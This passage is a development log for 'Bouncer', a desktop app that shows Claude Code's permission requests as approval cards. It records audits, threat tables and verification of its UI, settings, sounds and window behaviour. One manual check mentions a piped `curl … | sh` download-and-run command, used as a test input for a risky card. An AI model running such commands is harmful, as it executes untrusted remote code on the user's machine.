| Idle CPU / battery | Loop only while moving; breathe settles after ~10 s; blinks from one timer; measured |
| Motion sickness | OS reduced motion: no bounce, breathing, tracking, blink or greeting drop |
| Secret fragment kept in the log (`redact.rs`) | `json_values` ends a quoted value at the first `"` that isn't escaped (`\"`); fake-secret test built at run time |

`redact.rs` fix: `json_values` finds the closing quote with `find('"')`,
so in `"password":"ab\"cd"` it stops at the escaped quote and `cd` survives.
It must skip quotes preceded by an odd number of backslashes.

Phase 5a is done when:

- [x] All seven moods match "Meet Bouncer" (side-by-side screenshots at 84 px)
- [x] Physics bounce stable at any frame rate (tests); squash / stretch to spec
- [x] Eyes look toward the cursor, blink, squish, dizzy, greeting, done cheer
- [x] Reduced motion: no bounce, breathing, tracking, blink or drop
- [x] Idle CPU ~0% measured over 60 s (hidden strip, idle pill)

Verify (2026-10-03, Windows, debug app + Vite dev, fixtures fed through the
relay on a private test pipe, scratch `BOUNCER_RULES`; page inspected over
WebView2's debug port, debug builds only):

- Idle CPU, 60 s, app + all WebView2 processes: hidden strip ~0 ms; idle
  pill 235 ms = 0.39% of one core (was 0.65% before blinks became two
  repaints; 0.1% with blinks off). The page requests no frames once settled
  except the blink's two repaints.
- Approval card: Allow disabled → enabled 604 ms after the card's first
  paint; nothing focused (`document.activeElement` is `BODY`); the ball's
  box never overlaps the card or its buttons (ball bottom 32 px, card top
  37 px) for a plain and a risky card; a card sent during the greeting
  replaces it at once.
- Reduced motion (emulated): 0 frames in 3 s while working, still pose;
  60 fps again when it's turned off.
- Moods in the app: greeting, idle, working, done (cheer tilt), needs ("!"),
  risky (red, flat mouth); all seven on `design/sheet.html` next to the
  prototype's "Meet Bouncer": same shapes and colors.
- Diff reread: no `innerHTML`, no `focus()`, ball text is static ("z", "!");
  the sheet page is dev-only (not in `dist`).

Manual checks (Charan, 2026-10-03, Claude Code 2.1.289, Windows, debug app,
playground session in `default` permission mode):

- [x] Launch greeting (seen after a page reload; in dev the first load can
  take up to ~40 s on a busy machine, so the greeting comes then)
- [x] Working: jumps while Claude Code works
- [x] Needs you: card with the hopping "!" (`curl … | head -40`); Deny
  reached Claude Code ("Denied by PermissionRequest hook")
- [x] Mouse: face follows the cursor and recentres, a click squashes without
  opening the island, four clicks make him dizzy, the label opens the list
- [x] Paused: grey, eyes shut, "z", doesn't look
- [x] Reduced motion (Windows "Animation effects" off): no motion
- [x] Idle: Task Manager shows Bouncer at 0%
- Not seen live: risky (Claude Code rewrote `curl … | sh` into `curl … |
  head -40`, which isn't risky; covered by the 2.1.288 fixture in the app),
  the cheer when a session finishes (not reported). `git status` ran
  without a request (Claude Code allows it on its own) and `hello.txt`
  already existed, so the first prompt raised no card.
- Feedback: the pill and the whole island feel small. Changed (decision 7: one 125% island scale).
- [x] Re-check (Charan, 2026-10-04): the session list at 125% and the
  word-free greeting (Bouncer alone, centred in the pill) look good.
- [x] Approval card at 125% (Charan, 2026-10-04, a real Write request):
  same proportions as the prototype, Bouncer clear of the card, Allow armed,
  the path wraps in its box. Not re-checked at 125%: the session detail.
- [x] An approval card is never covered, moved, delayed or unfocused (tests + by hand)
- [x] `json_values` skips escaped quotes, with a run-time fake-secret test
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked before every push (merged as #10, tagged v0.5.0)


### Phase 5b audit (2026-10-04)

Scope (Charan): sounds; the settings screen with **Size**; the observe /
auto switch; keyboard access; screen reader order; contrast. Sources:
`main.rs` (tray, window, commands), `rules.rs` (`add`, `replace`, owner
checks), `hooks.rs` / `bin/bouncer.rs` (hook install), `styles.css`,
`size.ts`, the prototype (no settings screen in it yet), tauri 2.12.1
(`set_focusable`, `set_focus`, `additionalBrowserArgs`).

What exists: the window is created `focusable: false` (Phase 2: a card
never takes the keyboard, and one click on Allow / Deny leaves typing in
the terminal); the tray has Pause, Wipe history, Quit; `mode` lives in
`rules.toml`, written only by hand or by "Always allow" (`rules::add`:
read-back check, temp file + rename, owner-only); no sound; `size.ts` has
`SCALE = 1.25`.

Findings:

1. **No settings screen in the prototype.** The design rule says the
   prototype comes first: I draft a "Settings" state there (same tokens,
   rows, switches) and show it before building.
2. **Contrast (≥ 4.5:1) fails in three places**, measured from the
   prototype's colors: faint text `#6B7280` is 4.02 on the island and 3.61
   on raised (times, steps, notes); code line numbers `#4B5261` are 2.48;
   white on the red "rules" badge is 3.36. Smallest fixes: faint →
   `#7B8290` (5.04 / 4.52), line numbers → faint, the badge text → island
   color (5.79). Prototype first.
3. **Keyboard access without stealing focus.** `set_focusable` exists in
   tauri 2.12.1, so no plugin: the island stays non-focusable and becomes
   focusable only when the user opens it on purpose: tray "Open Bouncer" /
   "Settings…" (the tray is keyboard-reachable: Win+B on Windows) or the
   island's gear button. Esc or clicking elsewhere makes it non-focusable
   again. Clicking a card's buttons keeps today's behavior (typing stays in
   the terminal). A card arriving never moves focus. A global hotkey would
   need `tauri-plugin-global-shortcut` (a new dependency): not proposed.
4. **Sound and autoplay.** Web Audio, generated, no files. A page that was
   never clicked may not be allowed to start audio (Chromium autoplay
   policy); checked first in Implement. If blocked, the fix is a WebView2
   argument in `tauri.conf.json` (`--autoplay-policy=no-user-gesture-required`,
   keeping Tauri's own default arguments), no dependency. The AudioContext
   is suspended after each sound, so idle CPU stays ~0. macOS → Mac checks.
5. **Preferences (Size, Sound) need a home.** `rules.toml` is security
   policy; preferences go in their own `preferences.json` next to it
   (`serde_json`, already a dependency), with the same owner check and
   atomic write. Bad or missing file → defaults (Medium, sound on). Size
   is one of three values, never a free number.
6. **Mode switch** reuses the rules write: a new `set_mode` command takes
   only `"observe"` / `"auto"`, changes the one `mode = ...` line (or adds
   it), checks the file reads back as the same rules with the new mode,
   then replaces it atomically. The island shows the change like any edit.
7. **Not in Charan's 5b list, from the old plan:** hooks install /
   uninstall and "rules file" in settings. Installing from the island means
   writing `~/.claude/settings.json` with a diff + confirm in the island
   (security rule 6); opening the rules file in an editor needs an opener
   plugin (new dependency). Proposed: settings shows the rules file's path
   (text, copyable) and whether hooks are installed; install / uninstall
   stays in the `bouncer` CLI for the MVP.

Decisions (Charan, 2026-10-04):

1. **Keyboard on cards:** Tab order Deny, then Allow. Space on Allow works
   only once it is armed; Enter never approves. If the card in front
   changes while the island has focus, focus moves to the new card's Deny
   and Allow re-arms for 600 ms. "Always allow…" stays reachable and keeps
   its own confirm step (which arms too).
2. **Settings screen:** Size, Sound, Observe / Auto, Wipe history, and the
   rules file's location as plain copyable text. Hooks: status only
   ("installed" / "not installed: run `bouncer install-hooks`"). Install /
   uninstall stays in the CLI and moves to the Phase 9 installer; no button
   writes `~/.claude/settings.json` in 5b.
3. **Three sounds only:** needs you (a card, or a question in the
   terminal), risky (different, sharper), done (soft). None for
   auto-allowed or working, none while paused. One sound at a time;
   a repeat within 2 s is dropped.
4. **Contrast fixes as proposed** (faint `#7B8290`, line numbers use faint,
   red badge text dark), prototype first.
5. **Settings design approved** (prototype v0.8) with three fixes: the
   spec tables read on one line at any page width; Settings scrolls inside
   the island and the auto-allow confirm scrolls fully into view (at 125%
   on a 768-px-tall screen its buttons are fully visible: the island is
   never taller than the work area, then it scrolls); in the confirm, focus
   goes to Cancel, Esc cancels, Enter never turns auto on (spec rule 11).
6. **Sizes lowered** (Charan, after seeing 125% Settings): Small 100% /
   Medium 112% (default) / Large 125%. Settings is compact on its own (one-
   line hints, the rules path in 11-px wrapping mono, tighter rows), so at
   Medium it fits a 768-px screen without scrolling (checked: 507-px window
   on a 720-px work area, even with a 150-character dev path). Prototype
   v0.9 first.

Threats (5b):

| Threat | Fix |
| --- | --- |
| Auto mode switched on by accident | Turning auto on asks first (what auto means, risky still asks), and its confirm button arms like Allow (600 ms); turning it off doesn't ask |
| The page writes arbitrary text into `rules.toml` | `set_mode` takes an enum only; the backend edits the file and checks it reads back as the same rules with the new mode |
| Keyboard approves by accident | Allow is never focused automatically, Enter never approves (keydown blocked on Allow and "Add rule and allow"), Space only once armed; a new card in front while focused moves focus to its Deny and re-arms Allow; with no focus, a card's arrival never moves focus |
| The island takes the keyboard from the terminal | Focusable only after the user opens it on purpose; non-focusable again on Esc / blur; card buttons keep working without focus |
| `preferences.json` tampered or broken | Owner check as for `rules.toml`; only known values accepted, anything else → defaults |
| Sound wakes the CPU / annoys | Three short generated sounds, one at a time, repeats within 2 s dropped, context suspended after; mute saved; none while paused |
| Unreadable text | All text ≥ 4.5:1 (fixes above); color is never the only signal (existing rule) |
| Screen reader reads the island out of order | DOM order = reading order (head, card: who, what, reason, command, buttons); the card is announced once on arrival (`aria-live` polite, already on the island) |

7. **The settings button is a cog** (Charan): the first icon, a circle with
   eight rays, read as a light / dark theme switch. Prototype v0.10 first.

Verify (2026-10-04, Windows 1366 × 768, debug app, fixtures through the
relay on a private test pipe, scratch `BOUNCER_RULES`; page driven over
WebView2's debug port with focus emulated, so the OS focus was never taken):

- Settings at Medium (112%): 493 × 572 window on a 720-px work area, no
  scrolling; with the auto-allow confirm open the body scrolls and both
  confirm buttons are fully in view; focus on Cancel.
- Size: Small / Medium / Large saved to `preferences.json` and applied at
  once; Large is capped to 137% by the 40% rule on a 1366-wide screen.
- Mode: confirm opens in view, focus on Cancel, "Turn on" disabled for
  600 ms, Esc cancels, Enter does nothing, turning on writes `auto` (only
  that line), turning off doesn't ask; the island shows "Rules changed".
- Sounds: a new card → two sine notes, risky → two triangle notes, a
  finished session → one bell, muted → none; the audio context is
  suspended ~0.5 s after each. WebView2 lets an unclicked page play sound,
  so no browser argument was needed.
- Keyboard: a new card focuses its Deny; Tab skips an unarmed Allow and
  stays inside the island; Enter on an armed Allow does nothing; Space on
  Deny denies, Space on an armed Allow allows; the next card after a
  decision focuses its Deny and re-arms; settings controls in order, focus
  kept across re-renders; Esc closes settings and the list.
- Found and fixed: a card queued behind the "Allowed / Denied" message
  could arm while hidden (older than 5b); it now arms when it appears.
- Idle CPU, 60 s, app + WebView2: hidden strip 78 ms (0.1%), idle pill
  250 ms (0.4%, the blinks); no change from 5a.
- Contrast: every text color ≥ 4.5:1 on island and raised (faint 5.04 /
  4.52, risky badge 5.79); the "!" icon in a risk reason is a graphic
  (3.36, over the 3:1 for icons).
- Diff reread: no HTML sinks; every new command takes known values only
  (size names, mode names, booleans); the hook status reads Claude Code's
  settings file (≤ 1 MB) and returns only a word.

Manual checks (Charan, 2026-10-04, Claude Code 2.1.289, Windows):

- [x] Tray "Settings…": Tab moves through the controls; Size changes at once
- [x] After clicking the terminal, Esc goes to the terminal (the island gave
  the keyboard back, as designed; an open confirm stays until Cancel)
- [x] A real Write card: Tab skips the unarmed Allow (ring on "Always allow…")
- Reported "Enter and Space both turn auto on / off". Re-checked with real
  key presses over the debug port: Enter on the switch turns auto off (off
  never asks) and only opens the confirm when it's off; Enter on "Turn on
  auto-allow" does nothing; only Space or a click turns auto on. Found on
  the way: focus fell to nothing when a confirm closed; it now returns to
  the switch (or "Wipe…").
- [x] Second round (Charan, 2026-10-04): the soft "needs you" notes on a
  card; tray "Open Bouncer"; Tab order Deny → Allow once → Always allow;
  Enter does nothing on Allow, Space allows; the "done" bell; the risky
  card; mute; Narrator reads the island when you go to it.
- Found: opening from the tray with a card up didn't put focus (or the
  ring) on Deny; now it does, and the ring shows whenever the island has
  focus (it only has focus when opened on purpose).
- Narrator doesn't announce a new card by itself: the island never takes
  focus, and Narrator speaks live regions of the focused window. Decision
  (Charan): accept for now; the sounds alert; revisit in Phase 9.
- "Still asking in the terminal" after answering No there: Claude Code
  sends nothing after a No in its own prompt (no Stop either), so Bouncer
  can't know; "Waiting in terminal" after 2 quiet minutes, cleared by the
  session's next event (Phase 4 limit). A Yes after a timeout sends
  PostToolUse and clears it (no live recording yet; unit test). Found and
  fixed: a Yes in Claude Code's prompt while the card was still up left the
  card for ~100 s and then marked the session "asks in terminal"; now the
  tool's PostToolUse (same tool and input), Stop, a new prompt or the
  session's end clears that card ("answered in terminal").

Phase 5b is done when:

- [x] Settings state in the prototype, approved; then built to it (Size,
  Sound, Observe / Auto, Wipe history, rules file path, hook status)
- [x] Size Small / Medium / Large, saved, applied at once (40% cap kept)
- [x] Sounds (needs you, risky, done), generated; mute saved; none while
  paused; one at a time, repeats within 2 s dropped; idle CPU still ~0%
- [x] Observe / auto switch: confirm to turn on, `set_mode` checked write
- [x] Keyboard: open from the tray, Tab through settings and cards, Esc
  closes; Enter never approves; Space on Allow only when armed; a new card
  moves focus to its Deny; focus never taken from the terminal by a card
  (debug port + Charan by hand)
- [x] Contrast ≥ 4.5:1 everywhere (prototype first); screen reader order
  checked by hand (Narrator reads the island in order when you go to it; it
  doesn't announce a new card by itself: accepted, Phase 9)
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  before every push (local green: 130 Rust + 36 frontend; gitleaks clean)

## Phase 5c — Island motion

Charan, 2026-10-04. Its own PR, all four stages, after 5b is merged.

- **Grows out of the top edge** like the prototype: hidden → peek on
  hover → pill → open, morphing with the 320 ms spring. Growing: resize the
  window first, then animate inside it. Closing: animate first, then
  shrink the window.
- **Never animate an approval card's arrival**; the 600 ms arm still
  counts from when the card is fully visible.
- **The ticker** (the pill's step label) shows `+N −M` line counts for Edit
  / Write, computed from the hook input (Edit: old vs new text; Write: the
  new text's lines, since the old file is never read). Only the numbers are
  stored (two new activity-log fields), never the text.
- **Reduced motion** turns all of it off.
- Audit to settle: what "fully visible" means in the window-resize timing;
  where `+N −M` sits in the pill; MultiEdit; the activity-log field change.

### Phase 5c audit (2026-10-04)

Sources: the prototype (`.island` transitions, `.body` rise, Build spec
"Motion"), `main.ts` (`setShape`, `report`, `front` / arm, peek),
`styles.css`, `main.rs` (`fit`, `lay_out`, `place`), `code.rs` / `diff.rs`,
`activity.rs` (`Entry`), `approvals.rs` (session step and code pane).

What exists: width and corner radius move with a CSS transition (320 ms
spring, 200 ms ease-out when closing); height jumps. While the width moves,
the page reports a new size on every frame and `growUntil` keeps the larger
one, so the window is resized ~20 times per change and grows *with* the
island, not before it. `.body` and `.detail` replay the 6-px "rise" every
time they're rebuilt: when a card arrives (an animated card arrival) and on
every 30-s clock re-render. The hidden strip sits at the screen's top edge,
every other state 8 px below it, so hidden → pill moves the window.

Findings:

1. **The prototype has no height morph, no window and no peek.** Drawn
   first (v0.11): a "Phase 5c" row with "Play: wake, open, close" (strip →
   peek → pill → sessions → ticker pill → strip), the ticker pill, "Show
   window" (a dashed box for the OS window), "Slow ×4" (to see the order)
   and "Reduced motion". Hovering the strip for 300 ms peeks the pill.
2. **The morph is one Web Animation** on the island (width, height,
   min-height, top, radius, color) from the box it had to the box it gets:
   native, no dependency. Growing: 320 ms spring; closing: 200 ms ease-out
   (spec). A change in the middle starts from where the island is.
3. **Window order.** Growing: the page asks for the larger of the current
   and new size, the island waits at its old box until the viewport is that
   big (the page's `resize` event; 150 ms at most), then animates. Closing:
   the island animates inside, then the page asks for the new size. Two
   window resizes per change instead of one per frame. The spring
   overshoots ≤ 3% of the change (the curve peaks at 1.03): at most ~7 px a
   side for pill → wide, inside the 20 / 32 px shadow margin, so never cut.
4. **Grows out of the top edge.** The 8-px gap moves inside the window
   (top padding) and the window sits at the work area's top edge, so strip
   and pill share the window's top and the morph is continuous, like the
   prototype's `top: -1 → 8`. Cost: an 8-px transparent band above the
   island that takes clicks (the shadow margin already does on three
   sides). An island dragged elsewhere still hides to the top-centre strip
   (as now); it grows from its own top edge at its spot.
5. **A card is never animated in.** A card at the front (new, or the next
   one after "Allowed / Denied") is drawn at full size at once: no morph,
   no rise, one window resize. Nothing morphs while a card is in front, so
   its buttons never move. **"Fully visible"** = the viewport holds the
   whole island (2-px tolerance); the 600 ms arm starts then, not when the
   card was drawn (today: drawn). Until then Allow is disabled with an empty
   fill. The backend's own 600 ms counts from the request, earlier, so the
   page stays the stricter one. If the window never gets big enough, Allow
   never arms: fail safe (Deny and the terminal still work).
6. **Rise only when growing**, never on a re-render or a card (fixes the
   replay every 30 s).
7. **`+N −M`.** `code::line_counts(tool, input)` with the code pane's own
   `line_ops`: Edit old vs new; MultiEdit the sum over its edits; Write
   `+N` only (the old file is never read, so no `−`); NotebookEdit and other
   tools none; `replace_all` counts once (how many places needs the file).
   The session view sends `lines: [added, removed | null]`; the activity log
   gets two optional numbers `added`, `removed` (old day files still read;
   missing = none). In the pill: after the label, before a badge, 12-px mono
   tabular, `+N` green, `−M` (U+2212) red; the label shortens first, the
   numbers are never cut; the signs are the words. Only on the working pill
   for the session it shows; not in rows or the rail (not asked).
8. **Huge edits** (found on the way): `line_ops` keeps an n × m table; a
   10,000-line edit is a 400 MB table, and 5c would run it up to three times
   per edit (code pane, ticker, log). Proposed: above 1,000,000 cells it
   treats the edit as a whole replacement (all old lines `−`, all new `+`),
   so the pane and the counts stay correct-ish and memory stays ≤ 4 MB.
9. **Reduced motion:** no morph, no rise, the window resizes in one step
   (as today); the arm still counts from fully visible. Read live from
   `matchMedia`, so a change applies at once.
10. **Hidden means hidden:** the animation ends; no frame loop, no timers.

Threats (5c):

| Threat | Fix |
| --- | --- |
| An animation hides or delays a card, or moves its buttons | A card's arrival is never animated; nothing morphs while a card is in front; the arm starts when the card is fully visible |
| A click lands on Allow during a resize | Allow is disabled until 600 ms after the card is fully visible; the backend refuses an allow within 600 ms anyway |
| Window and island disagree (cut-off island, clicks lost) | Window grows to the larger size before the island moves, shrinks only after it stops; overshoot fits the shadow margin |
| Line counts carry agent text | `line_counts` returns two integers; the log stores numbers only (test) |
| A huge edit eats memory in the app | `line_ops` table capped at 1,000,000 cells, then whole-replacement counts |
| Motion sickness | Reduced motion: no morph, no rise, no overshoot |
| Idle CPU | Web Animations run only during a change; settled or hidden, nothing runs |

Decisions (Charan, 2026-10-04): prototype v0.11 approved, and all three
proposals: (1) the 8-px gap goes inside the window; (2) the line counts as
in finding 7; (3) `line_ops` capped at 1,000,000 cells.

Verify (2026-10-04, Windows 1366 × 768 at 100%, debug app built to a
scratch target and run beside Charan's own dev instance, fixtures through the
relay on a private test pipe, scratch `BOUNCER_RULES`; page sampled every
frame over WebView2's debug port; the OS focus was never taken):

- Strip → pill (a session starts): the window grew to 368 × 88 while the
  island was still the 5-px strip, then the island sprang open (top 0 → 9,
  peak 3 px over) and settled in ~330 ms; nothing left running.
- Pill → open: window 493 × 164 first, then the spring (peak 4 px over,
  inside the shadow margin). Open → pill: 200 ms ease-out inside the held
  window, then the window shrank.
- A card: drawn at full size in one frame, no animation; Allow stayed
  disabled with an empty fill until the window held it, the fill started
  then, and Allow was armed 617 ms after fully visible. Once (the first
  card after launch) the window took ~2 s to grow: Allow kept waiting the
  whole time, as designed.
- "Always allow…" with a card up: no morph; its button arms in 600 ms.
- Ticker: Edit `+3 −1`, Write `+4` only, Bash none; with a long file name
  the label shortens and the numbers stay whole (screenshot to Charan).
- Reduced motion (emulated): open and close in one step, no animation.
- Hidden: no animations, the window is the strip. The pill's window sits at
  the work area's top (0) with the island 9 px down inside it (8 × 112%).
- Idle CPU, settled idle pill, app + WebView2: 78 ms in 30 s (0.26%).
- Found and fixed: on Deny, the backend's next view (card gone) arrived
  before `decide` answered, so the pill flashed and the island grew back
  for "Denied" (a one-frame flash before 5c, a visible bounce with the
  morph). The message now shows from the press and is dropped if the
  backend refuses.
- Diff reread: no HTML sinks; the ticker is two numbers rendered with
  `textContent`; the log gains two integers; `line_ops` capped.

Manual checks (Charan, 2026-10-05, Claude Code 2.1.289, Windows):

- [x] A Write card appears at once; Allow's fill starts once it's fully
  shown; Deny shows "Denied" at once (no pill flash), then the island shrinks
- [x] "Always allow…" opens its preview with nothing moving
- [x] Tray "Open Bouncer" with a card up: the ring is on Deny at once
- Found: hovering the wake strip with no session made it flicker between
  strip and pill (the × too). Cause: with the gap inside the window, a mouse
  resting on the strip is in the gap above the peeked pill, which counted as
  leaving the island. Fixed: the peek ends when the mouse leaves the window
  (reproduced and re-checked over the debug port).
- Found: in Session detail the diff lines sat side by side in narrow green
  columns: the ticker's `.lines` class clashed with the code pane's. Fixed
  (renamed `.ticker`, prototype too); checked in the real window.
- [x] Strip hover (after the fix), drag, reduced motion; the ticker shows
  on the pill (with every edit needing a card, the card covers it: seen with
  "accept edits")
- Asked (Charan): react faster on hover. Decision: the pill peeks after
  **200 ms** (was 300; prototype v0.12 first).
- Found: closing (and opening) shows the pill ~60 px to the side, cut off,
  for one frame. Filmed and measured (Bouncer's x in every frame): when the
  window moves, WebView2 shows its old picture at the new spot for a frame.
  Moving and resizing in one native `SetWindowPos` call didn't help. Known
  limit of 5c. Decision (Charan): merge 5c as is; fix it in its own small
  PR right after, before 5d (see "Island window region" below).

Phase 5c is done when:

- [x] Prototype v0.11 approved (morph, window order, peek, ticker, reduced motion)
- [x] Strip → pill → open → wide grow from the top edge with the 320 ms
  spring, close with 200 ms ease-out; window grows first, shrinks last
- [x] A card appears at once; its arm counts from fully visible; nothing
  morphs under a card (checked over the debug port, frame by frame)
- [x] `+N −M` on the pill for Edit / MultiEdit, `+N` for Write; two numbers
  in the activity log, never the text; old log files still read
- [x] `line_ops` capped for huge edits
- [x] Reduced motion: all off; idle CPU still ~0%
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  before every push (local green: 137 Rust + 41 frontend; gitleaks clean)

## Island window region (after 5c, before 5d)

Charan, 2026-10-05. Its own small PR. Fixes 5c's one-frame jump: on
Windows the window stops moving while the island shows; it keeps one fixed
size and a window region (`SetWindowRgn`) marks the island's part. Outside
the region nothing is drawn and clicks reach the window underneath (tested
by hand on the test window with `WindowFromPoint`: outside → the window
below; on the pill → Bouncer).

- Windows only; macOS keeps resizing until it's tested there.
- The `unsafe` Windows calls live in one small module.
- Fail safe: if any region call fails, fall back to today's resizing; never
  leave a big invisible window catching clicks.
- A test that the region always contains the card's buttons.
- Prove with `WindowFromPoint` that clicks outside the island reach the
  window underneath.

### Island window region audit (2026-10-05)

Sources: `main.rs` (`fit`, `lay_out`, `place`, `keep_on_screen`, drag),
`main.ts` (`report`, `settle`, `armIfVisible`), `size.ts`, tauri 2.12.1 /
tauri-runtime-wry 2.12.1 / tauri-macros 2.7.1 sources.

What exists: the page reports its box (island + shadow margin + top gap) and
the window is resized and moved to exactly that box, so every width change
moves the window's left edge (the one-frame jump).

Findings:

1. **The frame.** The window gets one size that fits every view at the
   current Size and screen: the widest and tallest page (pill, open, wide,
   each at its own scale), computed by the page in `size.ts` and sent with
   the box. The box is drawn top-centred in it (as now), so only the region
   changes between views; the window moves only when the Size, the screen,
   hidden ↔ a dragged spot, or a drag changes it. With the island at its
   usual top-centre spot, hiding to the strip doesn't move it either.
2. **Region = the box**, in window pixels, top-centred. The frame is
   centred on the box and never passes the work area (the box's own
   monitor), so it can't straddle monitors with another DPI. Near a screen
   edge the frame narrows (then a width change there can still jump once).
3. **"Fully visible" needs a new signal**: the viewport is the frame now,
   always bigger than the card. `fit` is a sync command, so it runs on the
   main thread, and `run_on_main_thread` runs inline there
   (tauri-runtime-wry `send_user_message`): when the page's `fit` call
   returns, the region is set. The page keeps the last confirmed size; the
   arm starts when it holds the card (and the viewport does), and a grow
   morph starts when its `fit` returns (150 ms at most, as now).
4. **One small `unsafe` module** (`crates/app/src/region.rs`, Windows only):
   `SetWindowPos`, `CreateRectRgn`, `SetWindowRgn`, `DeleteObject`, declared
   from `user32` / `gdi32` (system libraries, no new crate). The geometry is
   a plain function next to it, tested.
5. **Fail safe:** if the handle or any call fails, the window goes back to
   exactly the box (today's resizing) and any region is removed, so a big
   invisible window never catches clicks. A refused region is freed.
6. **Drag:** the user drags the frame; the anchor is still its top centre.
   "Out of reach" is judged from the box's centre, not the frame's.
7. macOS: unchanged (resizes to the box) until it's tested there.

Threats:

| Threat | Fix |
| --- | --- |
| A big invisible window catches clicks | Region = the box; any failure → window back to the box, region removed |
| A card shows (or arms) clipped by an old region | Arm starts only after the `fit` holding the card has returned (region set) |
| The frame crosses monitors (DPI change) | Frame kept inside the box's work area |
| Leaked GDI region | Freed when `SetWindowRgn` refuses it (the system owns it otherwise) |
| `unsafe` misuse | One module; only our own window handle, on the main thread; no pointers but the handle |

Verify (2026-10-05, Windows 1366 × 768 at 100%, debug build in a scratch
target beside Charan's dev app, private test pipe; window and region read
with `GetWindowRect` / `GetWindowRgnBox`, clicks checked with
`WindowFromPoint`, nothing clicked):

- Strip, pill and open list: the window stayed at 303,0 760 × 628 for all
  three; only the region changed (204 × 6, 370 × 88, 495 × 164).
- Clicks: inside the region → Bouncer; 15 px left of it and 15 px below it
  → the window underneath, in every view.
- A drag (the frame moved to mid-screen): the island followed, and the frame
  shrank to the work area (760 × 470).
- Filmed three opens and three closes at that spot and tracked Bouncer's x
  in every frame: no frame jumps off and back (the same check catches 5c's
  jump, 156 → 218 → 156).
- A card: drawn in one frame with Allow waiting; the arm started when the
  `fit` showing it returned (one frame later), armed 602 ms after. Deny,
  Allow once and Always allow… all lie inside the region on screen.
- Fallback (`BOUNCER_NO_REGION=1`, debug only): no region, the window is
  exactly the island's box again (368 × 88, 493 × 164); a click just
  outside it reaches the window underneath.
- Idle CPU, settled idle pill, app + WebView2, 60 s: region on 1.28% /
  1.41%, region off 1.38%: the region adds nothing. (Higher than 5c's
  single 30-s 0.26% on a busier machine: Charan's dev app ran alongside.)
- Diff reread: the only `unsafe` is `region::win` (four Windows calls on our
  own handle, main thread); a refused region is freed; every failure path
  clears the region and sizes the window to the box.

Manual checks (Charan, 2026-10-05, Claude Code 2.1.289, Windows):

- [x] Open / close and session detail: no flicker or jump
- [x] Clicks right next to and below the island reach what's underneath
- [x] Drag the island, open / close there
- [x] Strip hover (200 ms); a card arrives and arms as before
- Asked: a minimize / maximize / close set next to the island. They're the
  terminal's own caption buttons behind it (Bouncer's window has no
  decorations); visible in the 5c screenshots too.

Done when:

- [x] Opening and closing (pill ↔ open ↔ wide) never move the window; filmed
  and measured: no one-frame jump
- [x] `WindowFromPoint`: outside the island → the window underneath; on the
  island → Bouncer
- [x] A test that the region always holds the card's buttons
- [x] Forced failure falls back to box-sized resizing (test + by hand)
- [x] Arm still counts from fully visible; idle CPU unchanged by the region
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local green: 142 Rust + 42 frontend; PR 13 CI green, merged 2026-10-05)

## Phase 5d — Sound pack

Charan, 2026-10-04. Its own PR, all four stages, after 5c is merged. 5b
ships the first three sounds (needs you, risky, done) as they are.

- **Theme: Bouncer is a club bouncer.** Sounds are funny and still say what
  happened (Charan, 2026-10-04).
- **All generated in code (Web Audio), no files**, each under ~1 s, nothing
  copied from Coucou or anywhere else.
- **Starting set** (Playful style):

  | Event | Sound |
  | --- | --- |
  | Launch | "yo!" whistle |
  | New session | door chime |
  | Needs you (card or question) | knock-knock + rising "ahem?" |
  | Risky request | record scratch + low buzzer |
  | Allowed | velvet rope "pop" + ding |
  | Denied | door slam "bonk" |
  | "Always allow" rule added | VIP stamp "ka-chunk" |
  | Auto-allowed | tiny click (off by default) |
  | Session done | mini "ta-da!" |
  | A tool failed / error | sad trombone |
  | Welcome back (away summary) | rising "heyyy" |
  | Poke (click on Bouncer) | boing |
  | Dizzy | cartoon whirl |
  | Paused | snore "zzz" |
  | Resumed | "bip-bip!" |
  | Auto-allow turned on | "cha-ching" |
  | History wiped | one of three, Charan picks: shredder "brrrt" / eraser squeak + "poof" / broom "swish" (each < 0.6 s) |

- **Styles:** Soft (default) and Playful (Charan, 2026-10-06: Retro
  dropped). Soft is the same ideas with the same rhythm and contour, a
  gentler timbre, 3 dB quieter.
- **On by default** (Charan, 2026-10-06): needs you, risky, done, tool
  failed, welcome back, launch "yo!". Everything else starts off and is
  turned on per sound in Settings.
- **Risky and needs you stay clearly different from the fun ones** (lower,
  harsher, insistent), so they're never ignored, in every style. In Soft
  they are less harsh, never easy to miss (Charan, 2026-10-06).
- **Settings:** volume, the style choice and per-sound on / off.
- **Rules:** never more than one sound at a time; a repeat within 2 s is
  dropped; frequent events stay quiet by default; nothing while paused;
  idle CPU ~0% (the audio context suspended between sounds).
- **Design first:** a listen-and-pick page in the prototype with every sound
  in every style, so Charan hears them all before they're built.
- Audit to settle: which events are "frequent" (auto-allowed, session
  started?), what "a tool failed" is in the hook data, the greeting sound
  vs the no-sound-at-launch rule (5b: the first view is quiet), and how
  volume and per-sound choices are stored (`preferences.json`).

### Phase 5d audit (2026-10-06)

Sources: this section, `sound.ts` (`cue`, `allowed`, `play`), `main.ts`
(where `cue` runs, the greeting, `savePrefs`), `prefs.rs`, `hooks.rs` (the
hook events we install), the 2.1.288 "denied in terminal" fixture, the
prototype (Settings, Build spec).

What exists (5b): three cues (needs you, risky, done) from two sine /
triangle notes each; one master on / off in `preferences.json`; one sound
at a time, a repeat within 2 s dropped, nothing while paused, the audio
context suspended after each sound; the first view only records what's
known (a reload stays quiet).

Findings:

1. **Order.** Design first: the listen-and-pick board goes into the
   prototype (v0.13; v0.14 after the first listen: two styles, three wipe
   options) with every sound in every style, made the same way the
   app will make them (oscillators, filtered noise, envelopes; no files, no
   samples). Charan marks each one keep / change. Nothing goes into the app
   until every sound is a keep.
2. **One recipe per sound, two styles.** Each sound is written once as a
   list of parts (tone or noise, timing, pitch contour); the style only
   changes the timbre: Playful as written; Soft = sine, slower attack,
   quieter, darker noise, 3 dB below Playful. So rhythm and contour can't
   drift between styles.
3. **Alarms grab attention in every style.** Needs you and risky mark
   their parts as alarms. In Soft they keep their wave (the buzz), lose only
   the harsh top (low-pass at 2.2 kHz), keep a quick attack, and play at the
   same level as in Playful: 2 dB above Playful's other sounds, 5 dB above
   Soft's (measured offline: −21.1 vs −26.1 dB RMS). Risky stays the
   lowest sound in the set. Both stay under 1 s.
4. **"A tool failed" has no event yet.** Bouncer installs `SessionStart`,
